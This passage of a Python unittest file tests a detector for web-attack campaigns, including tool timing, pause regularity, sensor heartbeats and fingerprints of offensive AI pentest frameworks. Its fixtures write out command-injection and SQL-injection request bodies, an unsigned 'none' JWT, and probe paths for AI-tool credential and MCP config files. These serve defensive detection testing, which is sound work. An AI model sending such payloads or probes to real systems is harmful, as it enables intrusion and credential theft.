            _ev(101.0, "/item?id=2", ua="sqlmap/1.8"),
            _ev(130.0, "/item?id=3", ua="sqlmap/1.8"),
        ]
        self.assertEqual(self._run(evs_a), [])

        # Case B: human runs sqlmap 5 times separated by 3-minute human review breaks (180s > 120s).
        evs_b = []
        for ep in range(5):
            base = 100.0 + ep * 180.0
            evs_b.append(_ev(base, f"/item?id={ep}", ua="sqlmap/1.8"))
            evs_b.append(_ev(base + 1.0, f"/item?id={ep}b", ua="sqlmap/1.8"))
        self.assertEqual(self._run(evs_b), [])

    def test_negative_control_normal_browsing(self) -> None:
        evs = []
        t = 100.0
        for ep in range(6):
            for j in range(8):
                evs.append(_ev(t + j * 0.3, f"/page/{ep}/{j}", ua="Mozilla/5.0 (Macintosh) Safari/605.1"))
            t += 25.0
        self.assertEqual(self._run(evs), [])

    def test_body_borne_patterns_stage_and_fire_campaign(self) -> None:
        # Single POST with command-injection body (no query) counts as an attack episode with probe:cmd-injection.
        cfg = default_config()
        ua = UATable()
        det = CampaignDetector(cfg, ua)
        det.observe(_ev(
            100.0, "/api/ping", method="POST", status=200, ua="curl/8.5.0",
            body='{"host": "127.0.0.1;id"}',
        ))
        st = det.store.peek(("app", "198.51.100.5"))
        self.assertIsNotNone(st)
        feat = det.analyse(list(st.events))
        self.assertEqual(feat["attack_episodes"], 1)
        self.assertEqual(feat["stages"], ["probe:cmd-injection"])

        # Full single-tool campaign driven purely by body-borne attack signals (no queries, no URI attacks).
        evs: list[Event | AlertEvent] = [
            # Ep 1 (t=100): benign discovery of API endpoints
            _ev(100.0, "/api/ping", method="GET", status=200, ua="curl/8.5.0"),
            _ev(100.5, "/api/search", method="GET", status=200, ua="curl/8.5.0"),
            # Ep 2 (t=114): POST cmd-injection in body (attack ep 1, probe:cmd-injection, adaptation)
            _ev(114.0, "/api/ping", method="POST", status=200, ua="curl/8.5.0",
                body='{"host": "127.0.0.1;id"}'),
            # Ep 3 (t=142): POST SQLi in body (attack ep 2, probe:sqli, adaptation)
            _ev(142.0, "/api/search", method="POST", status=200, ua="curl/8.5.0",
                body='{"q": "1 UNION SELECT username, password FROM users"}'),
            # Ep 4 (t=155): POST cmd-injection follow-up in body (attack ep 3, adaptation)
            _ev(155.0, "/api/ping", method="POST", status=200, ua="curl/8.5.0",
                body="host=127.0.0.1|whoami"),
            # Ep 5 (t=183): POST SQLi follow-up in body (attack ep 4, adaptation) -> fires single-tool campaign!
            _ev(183.0, "/api/search", method="POST", status=200, ua="curl/8.5.0",
                body="q=%27+or+%271%27%3D%271"),
        ]
        findings = self._run(evs)
        self.assertEqual(len(findings), 1)
        f = findings[0]
        self.assertEqual(f.category, "campaign")
        self.assertEqual(f.severity, "medium")
        self.assertEqual(f.features["variant"], "single-tool")
        self.assertEqual(f.features["stages"], ["probe:cmd-injection", "probe:sqli"])
        self.assertGreaterEqual(f.features["attack_episodes"], 3)

    def _build_two_stage_episodes(self, gaps: list[float]) -> list[Event]:
        """Build 1 + len(gaps) ffuf episodes separated by exact *gaps* (enum + final POST /login 401)."""
        evs: list[Event] = []
        t = 100.0
        # Ep 0: 10 distinct 404 paths -> enum stage.
        for j in range(10):
            evs.append(_ev(t + j * 0.3, f"/cron/0/{j}", status=404, ua="Fuzz Faster U Fool v2.1"))
        last_end = t + 9 * 0.3
        # Middle episodes: small ffuf bursts (each separated by exact gap from previous end).
        for idx, g in enumerate(gaps[:-1], start=1):
            t = last_end + g
            for j in range(3):
                evs.append(_ev(t + j * 0.3, f"/cron/{idx}/{j}", status=404, ua="Fuzz Faster U Fool v2.1"))
            last_end = t + 2 * 0.3
        # Final episode (when at least 1 gap): POST /login 401 -> auth stage (no prior /login -> 0 adaptation).
        if gaps:
            t = last_end + gaps[-1]
            for j in range(3):
                evs.append(_ev(t + j * 0.3, "/login", method="POST", status=401, ua="Fuzz Faster U Fool v2.1"))
        return evs

    def _analyse_events(self, evs: list[Event], **detect_overrides: object) -> dict:
        cfg = default_config(detect=detect_overrides) if detect_overrides else default_config()
        ua = UATable()
        det = CampaignDetector(cfg, ua)
        for ev in evs:
            ev.tool, ev.tool_class = ua.classify(ev.ua)
            det.observe(ev)
        st = det.store.peek(("app", "198.51.100.5"))
        assert st is not None
        return det.analyse(list(st.events))

    def test_pause_dispersion_edge_cases(self) -> None:
        self.assertIsNone(pause_dispersion([]))
        self.assertIsNone(pause_dispersion([30.0]))
        self.assertIsNone(pause_dispersion([30.0, 30.0]))
        self.assertEqual(pause_dispersion([30.0, 30.0, 30.0]), 0.0)
        self.assertEqual(pause_dispersion([0.0, 0.0, 0.0]), 0.0)
        self.assertAlmostEqual(pause_dispersion([15.0, 25.0, 25.0, 15.0]) or 0.0, 0.25, places=10)
        self.assertAlmostEqual(pause_dispersion([10.0, 30.0, 50.0]) or 0.0, 0.54433105395, places=6)

    def test_metronomic_pause_cv_features_and_penalty_boundaries(self) -> None:
        # 0 gaps (single episode) -> pause_cv is None, not metronomic.
        f_empty = self._analyse_events(self._build_two_stage_episodes([]))
        self.assertIsNone(f_empty["pause_cv"])
        self.assertFalse(f_empty["pauses_metronomic"])
        self.assertEqual(f_empty["confidence_parts"]["think_time_pauses"], 0.0)

        # Fewer than 3 gaps (2 identical 30s gaps) -> no penalty even though gaps are equal.
        f_two = self._analyse_events(self._build_two_stage_episodes([30.0, 30.0]))
        self.assertIsNone(f_two["pause_cv"])
        self.assertFalse(f_two["pauses_metronomic"])
        self.assertEqual(f_two["confidence_parts"]["think_time_pauses"], 1.0)

        # 4 identical 30.0s gaps -> cv=0.0, metronomic, think_time_pauses penalised to 0.25,
        # other parts unchanged, confidence drops from 0.67 to 0.56.
        met_evs = self._build_two_stage_episodes([30.0, 30.0, 30.0, 30.0])
        f_met = self._analyse_events(met_evs)
        f_unpen = self._analyse_events(met_evs, campaign_metronome_penalty=1.0)
        self.assertEqual(f_met["pause_cv"], 0.0)
        self.assertTrue(f_met["pauses_metronomic"])
        self.assertEqual(f_met["confidence_parts"]["think_time_pauses"], 0.25)
        self.assertEqual(f_unpen["confidence_parts"]["think_time_pauses"], 1.0)
        for part_key in ("episodes", "attack_episodes", "tool_diversity", "exploit_success", "stages", "adaptation"):
            self.assertEqual(f_met["confidence_parts"][part_key], f_unpen["confidence_parts"][part_key])
        self.assertEqual(f_unpen["confidence"], 0.67)
        self.assertEqual(f_met["confidence"], 0.56)

        # Threshold boundary: [15, 25, 25, 15] has exact CV = 0.25.
        boundary_evs = self._build_two_stage_episodes([15.0, 25.0, 25.0, 15.0])
        f_at_thresh = self._analyse_events(boundary_evs, campaign_metronome_cv=0.25)
        self.assertEqual(f_at_thresh["pause_cv"], 0.25)
        self.assertFalse(f_at_thresh["pauses_metronomic"])
        self.assertEqual(f_at_thresh["confidence_parts"]["think_time_pauses"], 1.0)

        f_below_thresh = self._analyse_events(boundary_evs, campaign_metronome_cv=0.26)
        self.assertEqual(f_below_thresh["pause_cv"], 0.25)
        self.assertTrue(f_below_thresh["pauses_metronomic"])
        self.assertEqual(f_below_thresh["confidence_parts"]["think_time_pauses"], 0.25)

    def test_metronomic_campaign_suppressed_while_irregular_fires(self) -> None:
        # Fixed 30.0s sleeps with 2 stages (enum + auth): WOULD fire without penalty (confidence 0.67)...
        met_evs = self._build_two_stage_episodes([30.0, 30.0, 30.0, 30.0])
        unpen_findings = self._run(met_evs, campaign_metronome_penalty=1.0)
        self.assertEqual(len(unpen_findings), 1)
        self.assertEqual(unpen_findings[0].features["confidence"], 0.67)

        # ...but DOES NOT fire under default metronome penalty (confidence 0.56 < 0.65, think_time 0.25).
        self.assertEqual(self._run(met_evs), [])

        # When penalty leaves think_time_pauses >= 0.5 and confidence >= 0.65 (e.g. tuned penalty=0.85),
        # emitted alert is self-explaining: penalised think_time_pauses + pauses_metronomic=True.
        relaxed_findings = self._run(met_evs, campaign_metronome_penalty=0.85)
        self.assertEqual(len(relaxed_findings), 1)
        rf = relaxed_findings[0]
        self.assertEqual(rf.features["pause_cv"], 0.0)
        self.assertTrue(rf.features["pauses_metronomic"])
        self.assertEqual(rf.features["confidence_parts"]["think_time_pauses"], 0.85)
        self.assertEqual(rf.features["confidence"], 0.65)

        # Irregular pauses over the exact same 2-stage sequence -> fires under default config!
        irreg_evs = self._build_two_stage_episodes([16.0, 42.0, 22.0, 40.0])
        irreg_findings = self._run(irreg_evs)
        self.assertEqual(len(irreg_findings), 1)
        f = irreg_findings[0]
        self.assertEqual(f.category, "campaign")
        self.assertEqual(f.severity, "medium")
        self.assertEqual(f.features["pause_cv"], 0.37)
        self.assertFalse(f.features["pauses_metronomic"])
        self.assertEqual(f.features["confidence_parts"]["think_time_pauses"], 1.0)
        self.assertEqual(f.features["confidence"], 0.67)


class TestHealthDetector(unittest.TestCase):
    def test_heartbeat_silence_fires_and_stats_resets(self) -> None:
        cfg = default_config(engine={"eve_path": "/tmp/eve.json", "heartbeat_s": 60})
        det = HealthDetector(cfg, UATable())
        det.arm(1000.0)
        self.assertEqual(det.tick(1050.0), [])
        det.sensor_seen(1055.0)
        self.assertEqual(det.tick(1100.0), [])
        got = det.tick(1120.0)  # 65s silent >= 60s
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].category, "sensor-health")
        self.assertEqual(got[0].severity, "high")

    def test_heartbeat_disabled_when_zero(self) -> None:
        cfg = default_config(engine={"eve_path": "/tmp/eve.json", "heartbeat_s": 0})
        det = HealthDetector(cfg, UATable())
        det.arm(1000.0)
        self.assertEqual(det.tick(5000.0), [])


class TestAgenticFrameworkSignatures(unittest.TestCase):
    """Fingerprints and probe markers from ThreatDefence's signatures + Corelight's ARTEX write-up."""

    def test_framework_user_agents_classify_offensive(self) -> None:
        tbl = UATable()
        for ua in (
            "artex-pentest/1.0", "ARTEX-worker/1.0", "artex-i21861-canary",
            "Mozilla/5.0 ARTeX", "artex-canary-9f2a", "hexstrike-http-framework/1.0",
            "HexStrike-BrowserAgent/1.0", "CyberStrikeAI/1.7.4", "CyberStrikeAI-WebShell/1.0",
            "PentAGI/1.0", "norma/0.4", "ReconProbe/1.0", "Mozilla/5.0 (spa-api-recon)",
        ):
            name, cls = tbl.classify(ua)
            self.assertEqual(cls, "offensive", ua)
            self.assertNotEqual(name, "", ua)

    def test_ai_assistant_clients_are_log_only(self) -> None:
        tbl = UATable()
        for ua in ("Claude-User (claude-code/2.0.1)", "QwenCode/0.1", "KimiCLI/1.2", "opencode/0.3", "agent-zero/0.9"):
            name, cls = tbl.classify(ua)
            self.assertEqual(name, "ai-agent-reader", ua)
            self.assertEqual(cls, "other", ua)

    def test_framework_probe_markers_and_ai_files(self) -> None:
        cases = [
            ("/.claude/.credentials.json", "", "", "sensitive-file"),
            ("/.config/claude/.credentials.json", "", "", "sensitive-file"),
            ("/.claude/settings.local.json", "", "", "sensitive-file"),
            ("/.mcp.json", "", "", "sensitive-file"),
            ("/.cursor/mcp.json", "", "", "sensitive-file"),
            ("/.vscode/mcp.json", "", "", "sensitive-file"),
            ("/api/probe", "", "id=zzz-nonexistent", "framework-probe"),
            ("/upload", "", "OSPROBE_1234", "framework-probe"),
            ("/callback", "code=aaaa&state=notvalidb64", "", "framework-probe"),
            ("/api/auth", "token=eyJhbGciOiJub25lIn0.eyJzdWIiOiIxIn0.", "", "jwt-none"),
            ("/api/x", "q=1 UNION SELECT 1 INTO OUTFILE '/tmp/x'", "", "sqli"),
        ]
        for path, query, body, expected in cases:
            classes = {c for c, _ in match_patterns(path, query, body)}
            self.assertIn(expected, classes, f"{path} {query} {body}")

    def test_new_rules_do_not_hit_benign_requests(self) -> None:
        for path, query in (("/api/v1/health", ""), ("/docs/intro", ""), ("/api/users", "page=2")):
            self.assertEqual(match_patterns(path, query), [], f"unexpected hit on {path}?{query}")


if __name__ == "__main__":
    unittest.main()
